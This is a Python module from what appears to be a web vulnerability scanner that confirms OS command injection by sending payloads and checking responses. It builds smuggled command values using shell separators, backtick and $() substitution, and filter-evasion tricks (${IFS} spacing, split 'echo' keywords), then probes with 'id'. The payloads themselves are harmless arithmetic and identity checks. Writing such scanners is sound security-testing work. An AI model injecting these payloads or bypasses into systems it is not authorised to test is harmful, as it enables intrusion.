"""Technique-aware OS command-injection (RCE) detection.

The RCE sibling of :mod:`core.detection.sqli_context` /
:mod:`core.detection.ssti_context` / :mod:`core.detection.lfi_context`. Instead
of flagging on a reflected payload, a response-time wobble, or a generic word
like "root" in the body, it proves the SHELL executed our command:

    command-exec   -- a command-substitution arithmetic ($((1337*31337)),
                      `set /a`, `expr`) wrapped in a unique marker makes the
                      COMPUTED product 41897569 appear inside the marker. The
                      payload carries only the operands, never the product, so
                      the product's presence proves shell evaluation.

    command-output -- `id` output (uid=NNN(..) gid=NNN(..)) appears, a shape that
                      cannot be reflected from the payload (which just says
                      "id") and is gated NEW-vs-baseline.

Time-blind RCE is intentionally NOT re-implemented here: the crawler's existing
timing detector (with the learning_db timing_thresholds) owns ``sleep``/``ping``
measurement. Every confirmation is reflection-stripped and baseline-gated. Pure
helpers are offline testable; the driver orchestrates them over an
``inject(value)`` boundary, exactly like the sibling engines.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse the canonical reflection stripper; fall back if unavailable
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover - exercised via crawler import paths
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out


class RCETechnique(str, Enum):
    COMMAND_EXEC = "command-exec"
    COMMAND_OUTPUT = "command-output"


# Unique marker + operands. 1337*31337 = 41897569 — an 8-digit product that is
# uncommon and does NOT contain either operand as a substring, so stripping the
# echoed operands cannot hide it. The marker makes an accidental "41897569" on
# the page unable to satisfy the wrapped form.
_MARK = "RCEz"
_A, _B = 1337, 31337
_RESULT = str(_A * _B)          # "41897569"
_MARKED_RESULT = f"{_MARK}{_RESULT}{_MARK}"

# `id` output shape: uid=0(root) gid=0(root). Specific enough that it cannot be
# reflected from a payload that merely contains "id".
_ID_OUTPUT_RE = re.compile(r'uid=\d+\([^)]*\)\s+gid=\d+\(', re.I)


@dataclass(frozen=True)
class RCEFinding:
    technique: RCETechnique
    payload: str
    confidence: int
    evidence: str


# --------------------------------------------------------------------------- #
# Command execution via computed arithmetic marker (primary)
# --------------------------------------------------------------------------- #

def command_exec_payloads(original_value: str = "") -> List[str]:
    """Separator-prefixed commands that echo a marker-wrapped computed product.

    Three families of variants, so a single filter class cannot drop them all:

      canonical      -- plain `echo RCEz$((A*B))RCEz`
      ${IFS}-spaced  -- same, but every space replaced by ``${IFS}`` so a
                        space-blocking WAF still lets it through (rce.md
                        "Space bypasses")
      echo-split     -- ``e""cho`` / ``e\\c\\h\\o`` splitting the keyword to
                        bypass simple ``echo``/``exec`` blocklists (rce.md
                        "Command obfuscation")
    """
    ov = original_value
    unix_echo = f"echo {_MARK}$(({_A}*{_B})){_MARK}"              # RCEz41897569RCEz
    ifs_echo = f"echo${{IFS}}{_MARK}$(({_A}*{_B})){_MARK}"
    split_echo = f'e""cho {_MARK}$(({_A}*{_B})){_MARK}'
    esc_echo = f"e\\c\\h\\o {_MARK}$(({_A}*{_B})){_MARK}"
    payloads: List[str] = []
    for sep in (";", "|", "||", "&&", "\n", "%0a"):
        payloads.append(f"{ov}{sep}{unix_echo}")
        payloads.append(f"{ov}{sep}{ifs_echo}")
    payloads.append(f"`{unix_echo}`")
    payloads.append(f"$({unix_echo})")
    payloads.append(f"$({ifs_echo})")
    payloads.append(f"{ov};{split_echo}")
    payloads.append(f"{ov};{esc_echo}")
    # Windows cmd: `set /a` evaluates arithmetic (no marker, product-gated).
    payloads.append(f"{ov}& set /a {_A}*{_B}")
    payloads.append(f"{ov}| set /a {_A}*{_B}")
    # POSIX expr fallback (no $(( )) arithmetic, e.g. restricted shells).
    payloads.append(f"{ov};expr {_A} \\* {_B}")
    return payloads


def confirm_command_exec(payload: str, response_text: str,
                         baseline_text: Optional[str] = None) -> bool:
    """The computed product appears in the (stripped, baseline-new) response.

    Accepts the marker-wrapped form (strongest) or the bare product (Windows
    `set /a` / `expr` produce no marker). Either way the payload carries only
    the operands, so a NEW product proves the shell computed it.
    """
    if not response_text:
        return False
    stripped = _strip_reflection(response_text, payload)
    if _MARKED_RESULT in stripped:
        return not (baseline_text and _MARKED_RESULT in baseline_text)
    if _RESULT in stripped:
        return not (baseline_text and _RESULT in baseline_text)
    return False


# --------------------------------------------------------------------------- #
# Command output (`id`) — secondary
# --------------------------------------------------------------------------- #

def command_output_payloads(original_value: str = "") -> List[str]:
    ov = original_value
    out = [f"{ov}{sep}id" for sep in (";", "|", "&&", "\n", "%0a")]
    out += ["`id`", "$(id)"]
    return out


def confirm_command_output(payload: str, response_text: str,
                           baseline_text: Optional[str] = None) -> Tuple[bool, str]:
    """`id` output present, NEW vs baseline, not a reflection of the payload."""
    if not response_text:
        return False, ""
    stripped = _strip_reflection(response_text, payload)
    if _ID_OUTPUT_RE.search(stripped):
        if baseline_text and _ID_OUTPUT_RE.search(baseline_text):
            return False, ""
        return True, "command output: `id` (uid=..(..) gid=..(..)) new vs baseline"
    return False, ""


# --------------------------------------------------------------------------- #
# Driver: probe -> inject commands -> confirm execution
# --------------------------------------------------------------------------- #

def probe_and_confirm_rce(
    inject: Callable[[str], Optional[str]],
    *,
    original_value: str = "",
    baseline_text: Optional[str] = None,
) -> Optional[RCEFinding]:
    """Run the technique-typing RCE process against an ``inject`` boundary.

    ``inject(value)`` sends ``value`` and returns the response body (or None).
    Tries the computed-arithmetic marker (strongest), then `id` output; returns
    the FIRST confirmed :class:`RCEFinding`, else None. Time-blind RCE is handled
    by the crawler's timing detector, not here.
    """
    if baseline_text is None:
        baseline_text = inject(original_value)

    for payload in command_exec_payloads(original_value):
        resp = inject(payload)
        if resp and confirm_command_exec(payload, resp, baseline_text):
            return RCEFinding(RCETechnique.COMMAND_EXEC, payload, 95,
                              f"shell computed {_A}*{_B} -> {_RESULT} (command executed)")

    for payload in command_output_payloads(original_value):
        resp = inject(payload)
        if not resp:
            continue
        ok, evidence = confirm_command_output(payload, resp, baseline_text)
        if ok:
            return RCEFinding(RCETechnique.COMMAND_OUTPUT, payload, 90, evidence)
    return None
